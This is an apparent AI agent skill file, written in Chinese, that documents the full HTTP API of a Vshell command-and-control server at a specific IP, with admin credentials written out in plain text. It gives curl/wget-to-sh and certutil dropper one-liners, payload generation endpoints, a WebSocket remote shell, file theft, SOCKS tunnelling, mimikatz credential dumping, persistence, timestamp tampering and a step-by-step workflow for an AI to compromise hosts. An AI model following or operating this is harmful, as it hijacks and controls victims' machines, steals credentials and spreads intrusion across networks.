---
name: vshell-operator
description: |
  通过 HTTP API 全自动操控 Vshell C2 平台（v2.10.x，Web 端口 http://149.104.29.190:19202）。
  覆盖：登录鉴权、客户端管理、监听器管理、隧道、文件管理、终端(WebSocket)、截图/屏幕流、
  插件运行、载荷生成下载、持久化安装、设置与通知。当用户要求查看/操作 vshell、上线主机、
  生成载荷、开监听、建隧道、列文件、执行命令时使用本 skill。
---

# Vshell Operator — Vshell C2 平台 API 全操控

## 0. 目标与凭据（本环境实际值）

- **BASE**: `http://149.104.29.190:19202`
- **账号**: `admin`
- **密码**: `malsAIMSLpaow223asma`
- **版本**: 2.10.1（前端 vue-vben-admin，后端 Gin）

## 1. 鉴权机制（关键）

1. **登录换 JWT**（明文 JSON，密码不做 md5）：

```bash
curl -s -X POST "$BASE/api/login" -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"malsAIMSLpaow223asma"}'
```

返回结构：`{"code":0,"message":"ok","result":{"token":"<JWT>","userId":"1","username":"admin",...},"type":"success"}`

2. **所有业务 API 携带头：`Token: <JWT>`**（注意：不是 `Authorization`，也不是 Basic Auth；无 Bearer 前缀）。
3. `/index.html`、`/assets/*` 等静态资源走 **HTTP Basic Auth**；`/api/*` 一律走 Token 头。
4. JWT 有效期约 12 小时（iat/exp 差 43200s）。过期重登即可。
5. 响应统一格式：`code==0` 成功；`code==-1` 失败看 `message`；HTTP 401 = token 失效需重登。

## 2. 标准调用模板

```bash
BASE="http://149.104.29.190:19202"
TOKEN=$(curl -s -X POST "$BASE/api/login" -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"malsAIMSLpaow223asma"}' \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['result']['token'])")

# POST 接口（绝大多数）
curl -s -H "Token: $TOKEN" -H "Content-Type: application/json" \
  -X POST -d '<JSON_BODY>' "$BASE/api/<endpoint>"

# GET 接口（少数）
curl -s -H "Token: $TOKEN" "$BASE/api/<endpoint>"
```

或直接用配套脚本（推荐，自动缓存 token）：

```bash
python3 ~/.workbuddy/skills/vshell-operator/scripts/vshell.py login
python3 ~/.workbuddy/skills/vshell-operator/scripts/vshell.py call POST client/list '{"page":1,"pageSize":20}'
python3 ~/.workbuddy/skills/vshell-operator/scripts/vshell.py call GET setting/get
```

## 3. 功能模块与接口全表

### 3.1 会话/框架类（GET，无参数）

| 接口 | 说明 |
|---|---|
| `/api/getUserInfo` | 当前用户信息（realName/roles/desc） |
| `/api/getPermCode` | 权限码 |
| `/api/getMenuList` | 菜单树 |
| `/api/logout` | 登出 |

### 3.2 仪表盘

| 接口 | 方法 | 参数 | 说明 |
|---|---|---|---|
| `/api/dashboard/info` | POST | `{}` | 平台状态：客户端数/在线数/监听器数/流量/CPU/内存/版本/licTime 等 |

### 3.3 客户端管理（上线主机）— POST

| 接口 | 参数 | 说明 |
|---|---|---|
| `/api/client/list` | `{"page":1,"pageSize":20,"status":true}` | 主机列表。status=true 只看在线。返回字段：`Id,IsConnect,VerifyKey,Tp,Addr,Remark,Status,LocalIP,UserName,HostName,Location,OsName,ProcessName,Flow,Rate,MaxConn,NowConn` |
| `/api/client/add` | `{"id":<监听器Id>,"arch":"linux_amd64","format":"bin","proxy":"","upx":false}` | **生成载荷**。arch 可选 `linux_amd64/linux_i386/linux_arm64/linux_arm/darwin_amd64/darwin_arm64/windows_amd64/windows_i386`；format 仅 shellcode 类需要：`bin/c/raw` |
| `/api/client/editremark` | `{"id":<主机Id>,"remark":"..."}` | 改备注 |
| `/api/client/dellist` | `{"id":<主机Id>}` | 下线/删除会话（谨慎） |
| `/api/client/delfile` | `{"id":<主机Id>}` | 删除客户端落地文件（谨慎） |
| `/api/client/delprocess` | `{"id":<主机Id>}` | 杀客户端进程（谨慎，等于自毁） |

### 3.4 监听器管理 — POST

| 接口 | 参数 |
|---|---|
| `/api/listener/list` | `{"page":1,"pageSize":20,"status":true,"mode":"tcp"}`（status/mode 可选） |
| `/api/listener/add` | 完整对象，见下 |
| `/api/listener/edit` | 同 add（需带 Id） |
| `/api/listener/editremark` | `{"id":<Id>,"remark":"..."}` |
| `/api/listener/del` | `{"id":<Id>}` |
| `/api/listener/dellist` | `{"id":<Id>}` |
| `/api/listener/start` | `{"id":<Id>}` |
| `/api/listener/stop` | `{"id":<Id>}` |

listener 对象字段（实测响应样例，add/edit 时按 Mode 给字段）：

```json
{
  "Id": 5, "Mode": "tcp",            // tcp | kcp(UDP) | ws | dns | doh | dot | oss
  "Remark": "", "ListenAddr": "0.0.0.0:18501",
  "ConnectAddr": "149.104.29.190:18501",  // 外网连接地址
  "WsConnectAddr": "", "DNSDomain": "", "PublicDNS": "",
  "DisconnectTimeout": 30, "PingInterval": 10,
  "Vkey": "qwe123qwe", "EncryptSalt": "qwe123qwe",
  "OssUrl": "", "MaxDNSsize": 512, "Status": true
}
```

- 上线命令查看仅 `tcp` / `ws` 模式监听支持。
- 客户端通过 `ConnectAddr` 回连，`Vkey/EncryptSalt` 为认证与流量加密盐。

#### 上线命令查看（一键上线 dropper，逆向自 ListenerScriptDrawer）

监听器列表点"上线命令查看"就是按下列规则拼字符串（**纯前端拼接，无独立 API**）：

- 基础地址：取 `record.ConnectAddr`；若以 `ws://`/`wss://` 开头 → `https://<host>`，否则 `http://<ConnectAddr>`
- 命令模板（按 Mode 选择 dropper 短路径）：

| 平台 | Mode=tcp | Mode=ws |
|---|---|---|
| Linux | `(curl -fsSL -m180 http://<HOST:PORT>/slt \|\| wget -T180 -q http://<HOST:PORT>/slt)\|sh` | 同结构，路径换 `/slw` |
| Windows | `certutil.exe -urlcache -split -f http://<HOST:PORT>/swt C:\Users\Public\run.bat && C:\Users\Public\run.bat` | 路径换 `/sww` |

> dropper 短路径对照：`/slt`=Linux-TCP、`/slw`=Linux-WS、`/slk`=Linux-KCP、`/swt`=Win-TCP、`/sww`=Win-WS、`/swk`=Win-KCP。
> **这些路径挂在监听器端口上（如 18501），不是 Web 端口 19202**——监听器服务同时提供 loader 分发。
> KCP 模式监听器不显示该按钮（前端 ifShow 限制），但 dropper 路径 `/slk`、`/swk` 存在。

#### 全命令矩阵（客户端管理/下载页，数据来自 `dashboard/info` 的 `Port`、`bridge_host`、`bridge_cdn_host`）

```text
Linux:
  TCP:            (curl -fsSL -m180 http://<bridge_host>:<Port>/slt || wget -T180 -q http://<bridge_host>:<Port>/slt)|sh
  WebSocket:      同上，路径 /slw
  KCP:            同上，路径 /slk
  CDN WebSocket:  host 换 <bridge_cdn_host>，路径 /slw
Windows:
  TCP:            certutil.exe -urlcache -split -f http://<bridge_host>:<Port>/swt C:\Users\Public\run.bat && C:\Users\Public\run.bat
  WebSocket:      路径 /sww
  KCP:            路径 /swk
  CDN WebSocket:  host 换 <bridge_cdn_host>，路径 /sww
```

快捷生成：`python3 ~/.workbuddy/skills/vshell-operator/scripts/vshell.py oneliner <监听器Id>`（自动取 listener 的 ConnectAddr/Mode 拼好 Linux+Windows 两条命令）

### 3.5 隧道管理 — POST

| 接口 | 参数 |
|---|---|
| `/api/tunnel/list` | `{"page":1,"pageSize":20}` |
| `/api/tunnel/add` | `{"ClientId":<主机Id>,"Mode":"socks5","Port":11080,"Remark":"","Username":"","Password":"","Target":""}` |
| `/api/tunnel/edit` | 同 add 带 Id |
| `/api/tunnel/editremark` | `{"id":..,"remark":".."}` |
| `/api/tunnel/del` / `dellist` | `{"id":<隧道Id>}` |
| `/api/tunnel/start` / `stop` | `{"id":<隧道Id>}` |

Mode 取值：`socks5`（Socks5隧道）、`http`（HTTP隧道）、`tcp`（TCP代理）、`udp`（UDP代理）。
- socks5/http 才填 Username/Password；tcp/udp 代理填 `Target`（`IP:端口`）。
- 隧道开启后在**服务端 BASE 的 Port** 上提供代理服务。

### 3.6 文件管理 — POST（注意：参数键全小写）

| 接口 | 参数 | 说明 |
|---|---|---|
| `/api/file/getdisk` | `{"id":2}` | 列磁盘/根 |
| `/api/file/ls` | `{"id":2,"path":"/etc"}` | 列目录。返回 `items:[{name,isDir,time,mode,size}]` |
| `/api/file/cat` | `{"id":2,"path":"/path/file"}` | 读文件，返回 `{"content":"..."}` |
| `/api/file/edit` | `{"id":2,"path":"..","content":"..."}` | 写文件（timeout 600s） |
| `/api/file/mkdir` | `{"id":2,"path":"/new/dir"}` | 建目录 |
| `/api/file/touch` | `{"id":2,"path":"/new/file"}` | 建空文件 |
| `/api/file/mv` | `{"id":2,"path":"旧","name":"新路径或新名"}` | 移动/重命名 |
| `/api/file/rm` | `{"id":2,"path":".."}` | 删除（谨慎） |
| `/api/file/rmlist` | `{"id":2,"pathList":["..",".."]}` | 批量删除（谨慎） |
| `/api/file/modifytime` | `{"id":2,"path":"..","time":"2026-01-01 00:00:00"}` | 改时间戳 |
| `/api/file/wget` | `{"id":2,"url":"http://..","path":"保存路径"}` | 让客户端下载文件 |
| `/api/file/upload` | multipart/form-data，字段含 id/path/文件 | 上传到客户端（timeout 24h） |
| `/api/file/downloadtoserver` | `{"id":2,"path":".."}` | 客户端文件拉到 vshell 服务端 |
| `/api/file/downloadtooss` | `{"id":2,"path":".."}` | 推到 OSS |
| `/api/file/getdownloadper` | `{"id":2,"path":".."}` | 获取下载进度/权限 |
| `/download/file/downloadtobrowser?id=..` | GET | 从服务端下载到浏览器 |

> 大小写实测结论：file 模块全部**小写键**（`id/path`），client/listener/tunnel 模块用 **PascalCase**（`Id/ClientId`）。

### 3.7 终端（交互 Shell）

- 启动会话：`POST /api/terminal/shell` `{"id":<主机Id>,"cols":128,"rows":40,"type":"bash"}`（type 可选，客户端按平台自选）
- **WebSocket 双向流**：`ws://149.104.29.190:19202/api/terminal/ws?id=<主机Id>&token=<JWT>`
  - 连上即 attach 到 PTY，直接收发原始字节（xterm.js AttachAddon 模式），输入即命令，输出即回显。
- Python 最小示例：

```python
import json, requests, websocket
BASE="http://149.104.29.190:19202"
tok=requests.post(BASE+"/api/login",json={"username":"admin","password":"malsAIMSLpaow223asma"}).json()["result"]["token"]
requests.post(BASE+"/api/terminal/shell",headers={"Token":tok},json={"id":2,"cols":120,"rows":40},timeout=30)
ws=websocket.create_connection(f"{BASE.replace('http','ws')}/api/terminal/ws?id=2&token={tok}",timeout=10)
ws.send("id; uname -a\n"); import time; time.sleep(3)
print(ws.recv())
```

### 3.8 截图与屏幕流

| 能力 | 方式 |
|---|---|
| 单帧截图 | `GET /api/screenshot/get?id=<主机Id>&quality=50`（timeout 120s，返回图片） |
| 实时屏幕 | `WS /api/screen/ws?id=<主机Id>&token=<JWT>` |

> 仅带 GUI/桌面会话的客户端可用；无桌面（如纯 service 进程）返回 `connection error`。

### 3.9 插件运行（内存执行）— POST

| 接口 | 参数 |
|---|---|
| `/api/runner/list` | `{}` → 插件清单（实测：AddUser.dll / fscan.x64.elf / gost.x64.exe / gost.x64.so / mimikatz.x64.exe） |
| `/api/runner/runplugin` | `{"id":<主机Id>,"name":"<插件名>",...插件参数}` |

> runplugin 会在目标机内存执行插件（如 mimikatz 抓凭据），仅在用户明确指令下执行。

### 3.10 持久化（自启动安装）— POST

| 接口 | 参数 |
|---|---|
| `/api/install/install` | `{"id":<主机Id>,"name":"<插件/方式名>"}` |
| `/api/install/remove` | `{"id":<主机Id>,"name":"..."}` |

### 3.11 载荷下载端点（GET，需 Token）

| 端点 | 说明 |
|---|---|
| `/download/listen?arch=<arch>` | 生成并下载 listener 侧二进制 |
| `/download/listendll?arch=<arch>` / `?arch=<arch>&loader=1` | listener DLL（可选 loader 版） |
| `/download/dll?arch=loader` / `/download/dll?id=<监听器Id>` | 客户端 DLL / 按监听器生成 |
| `/download/shellcode?arch=<arch>` | shellcode（配合 client/add 的 format） |
| `/download/stage?arch=<arch>` | 分阶段 stage |
| `/download/stageless?id=<监听器Id>` | 无阶段 stageless 载荷 |
| `/download/ebpf` | ebpf 客户端 |

### 3.12 设置与通知

| 接口 | 方法 | 参数 |
|---|---|---|
| `/api/setting/get` | GET | — （返回 dingding_access_token/dingding_key_word/wx_key） |
| `/api/setting/edit` | POST | 同字段，配置钉钉/企微上线推送 |

## 4. 典型工作流（AI 按此顺序操作）

1. **态势感知**：`login` → `dashboard/info` → `client/list` → `listener/list`。
2. **开新监听**：`listener/add`（tcp 模式，ListenAddr=`0.0.0.0:<port>`，ConnectAddr=公网IP:port）→ `listener/start`。
3. **取上线命令**：`vshell.py oneliner <监听器Id>` 直接生成 Linux/Windows 一键 dropper 命令（见 3.4 上线命令查看）。
4. **生成载荷**：`client/add`（id=监听器Id, arch=目标平台）→ 记录返回的文件；或直接 GET `/download/stageless?id=<监听Id>`。
5. **上线确认**：轮询 `client/list`（status:true）直到新主机出现，记 `Id`。
6. **信息收集**：`file/ls` 看目录 → `file/cat` 读文件 → `terminal/shell` + WS 执行命令。
7. **横向/代理**：`tunnel/add` socks5 → 本地 `curl --socks5 BASE_IP:Port` 使用。
8. **收尾**：`tunnel/stop/del`、`listener/stop`；**未经用户明确要求不要执行 `client/delprocess`、`client/delfile`、`file/rm*`、`install/*`、`runner/runplugin`**。

## 5. 错误与坑位速查

| 现象 | 原因/处理 |
|---|---|
| HTTP 401（静态资源） | 用 Basic Auth `admin:malsAIMSLpaow223asma` |
| HTTP 401（/api） | Token 缺失/过期 → 重新 login |
| `code:401`（JSON） | JWT 过期（约 12h）→ 重登 |
| `id error` | file 模块用了 `Id`，应改小写 `id` |
| `connection error` | 目标主机掉线（客户端连接不稳定会自愈重连），稍后重试 |
| 截图失败 | 客户端无 GUI 桌面会话 |
| 中文乱码 | 终端 WS 输出为原始字节流，按需 decode（客户端多为 UTF-8） |

## 6. 备选控制路径（当 HTTP API 不够用时）

1. **WebSocket 直连**（终端/屏幕）：`/api/terminal/ws`、`/api/screen/ws`，见 3.7/3.8。
2. **浏览器 UI 自动化**（兜底）：Basic Auth 直接进 Web，用 Playwright/Browser Use 操作 `http://149.104.29.190:19202/index.html`，适合 API 字段不确定时抓真实请求。
3. **读源码补语义**：Vshell 前后端开源（GitHub 搜 Vshell），遇到未文档化字段可直接查源码确认。
4. **封装 MCP**：把本 skill 的脚本封装为 MCP server 工具（login/list_clients/run_cmd/ls_file...），让 AI 以工具调用方式零出错操作。
